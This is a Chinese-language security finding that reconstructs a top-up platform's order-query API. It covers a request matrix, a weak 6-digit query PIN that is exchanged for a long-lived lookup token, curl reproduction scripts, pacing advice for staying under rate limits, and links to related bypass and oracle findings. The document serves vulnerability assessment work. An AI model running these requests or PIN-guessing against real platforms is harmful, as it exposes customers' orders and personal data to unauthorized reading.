# 多品牌代充平台 POST /api/orders/query 契约还原与判定集

## 1. 入口与契约

- 入口：`POST https://api.<平台域>/api/orders/query`
- 必填头：`Content-Type: application/json`；`X-Site-Assertion: <品牌站断言>`（匿名可取）
  - 可选/常见：`X-Site-Host: <品牌站域>`、`Origin: https://<品牌站域>`
  - 断言来源：`GET https://api.<平台域>/api/content/site?host=<品牌站域>` → `data.siteAssertion`
- Body：
  ```json
  {"query": "<订单号或下单邮箱>", "password": "<6 位数字查询口令>"}
  ```
- 契约还原依据（离线 chunk，未新增抓包）：
  - chunk `2628` → `module 62628`：`bL(e){await (0,a.B2)("/api/orders/query", e)}`，`B2` 固定 `POST + JSON`
  - `oqpage.js` 调用点：`(0,g.bL)({query: i.trim(), password: d.trim()})`

## 2. 判据矩阵（四发定型）

| 编号 | 请求差异 | 期望 | 含义 |
|---|---|---|---|
| P1 | 订单号 + 正确口令 | `200` / ~1339B，`data.order` 整单 + `lookupToken`(12 位) | 口令为唯一门槛，且被兑换成长期读单令牌 |
| P2 | 只传 `query` | `400` / 117B `INVALID_INPUT`，「请输入订单号或邮箱，并填写查询密码。」 | `password` 是必填硬门槛（此前「仅凭单号恒 400」的根因） |
| P3 | 订单号 + 错口令 `000000` | `404` / 141B `ORDER_NOT_FOUND`，文案含「请检查邮箱/订单号和查询密码是否正确」 | 错口令与不存在单**同形同字节** → 无口令正确性 oracle、无订单存在性 oracle |
| E1 | 换他租户断言 + 正确口令 | `404` / 141B 同形 | 租户严格按断言 payload 的 host 隔离，跨租户读单不成立 |
| E3 | 完全不带断言 | `404` / 89B「未找到对应订单。」 | 比 141B 短，是「没走对租户通道」而非「单不存在」 |

P1 响应关键字段（订单已作废状态，仍可读）：
```json
{"success":true,"data":{"order":{
  "orderNo":"<SELF_ORDER_NO>",
  "email":"pro******8c3@gmail.com",
  "status":"voided",
  "amount":"¥78",
  "paymentAmount":"¥78",
  "fulfillment":{"route":"manual","status":"manual_pending",
                 "deliveryKind":"code","deliveryAvailable":false},
  "lookupToken":"<REDACTED>"
}}}
```

## 3. 为什么算 weak-password（而不是 IDOR）

- 口令空间只有 10^6（纯 6 位数字），无强度策略、无验证码、无失败计数；本次 6 发连续请求全程无 `429`、无封禁迹象。
- 更关键的是**凭据升级**：6 位一次性口令通过后，服务端回吐 12 位 `lookupToken`。该 token 是长期有效的读单能力，可原样塞进
  `GET /api/orders/{orderNo}?lite=1` 的 `X-Order-Lookup-Token`，此后不再需要口令。
  即「一次弱口令命中 = 该订单永久可读」。
- 反向价值同样明确：本接口**不能**用来探测订单是否存在（P3/E1 同形），也**不能**跨租户读单，所以它不是 IDOR/BOLA，
  也不该被写成「仅凭单号读单」。

## 4. 复现脚本（bash）

```bash
API='https://api.<平台域>'; SITE='<品牌站域>'
AS=$(curl -sS -k --noproxy '*' "$API/api/content/site?host=$SITE" \
     | python3 -c 'import sys,json;print(json.load(sys.stdin)["data"]["siteAssertion"])')
Q='<自控订单号或下单邮箱>'; P='<6位数字口令>'

q(){ curl -sS -k --noproxy '*' -w '\n[http=%{http_code} %{size_download}B]\n' \
      -X POST "$API/api/orders/query" -H 'Content-Type: application/json' \
      -H "Origin: https://$SITE" -H "X-Site-Host: $SITE" -H "X-Site-Assertion: $AS" \
      -d "$1"; sleep 3.2; }

q "{\"query\":\"$Q\",\"password\":\"$P\"}"                  # P1 期望 200 + lookupToken
q "{\"query\":\"$Q\"}"                                       # P2 期望 400 INVALID_INPUT
q "{\"query\":\"$Q\",\"password\":\"000000\"}"               # P3 期望 404 ORDER_NOT_FOUND
```

读单验证（兑换出的 token）：
```bash
curl -sS -k --noproxy '*' "$API/api/orders/<订单号>?lite=1" \
  -H "X-Site-Assertion: $AS" -H "X-Order-Lookup-Token: <lookupToken>"
```

## 5. 常见失败原因

1. **忘带或带错品牌站断言** → 恒 404（89B 无断言 / 141B 断言租户不符）。最容易把它误读成「单不存在」或「口令错」。
2. **走代理** → 响应被改写或 TLS EOF，必须 `--noproxy '*'` 直连。
3. **只传 query** → 400，别据此判断「接口不支持查询」。
4. **订单已作废** → 仍返回 200 整单，但 `fulfillment.deliveryAvailable=false`；不要当成接口失效或口令错误。
5. **频控** → 本入口 6 发无 429，但同族接口约 10 发/40s 限流；串行 ≥3s，单入口 ≤50 发。

## 6. 相关条目

- `kb#27965` 建单侧 `X-Site-Host` 省略即跳过断言与 30 分钟下单频控（自控订单来源）
- `kb#27802` 建单未付款即下发 redeemCode/lookupToken；`/api/redeem/verify` 单凭码反查整单
- `kb#27946` `GET /api/orders/{orderNo}?lite=1` 订单存在性 oracle（真实单 401/145B vs 伪单 404/89B）
- `kb#28137` nohost 组不跳过订单级令牌；query 仍按断言租户作用域（负面情报）
- `kb#28123` `/api/redeem/verify` 零凭据码→整单（含订单作废后仍可查）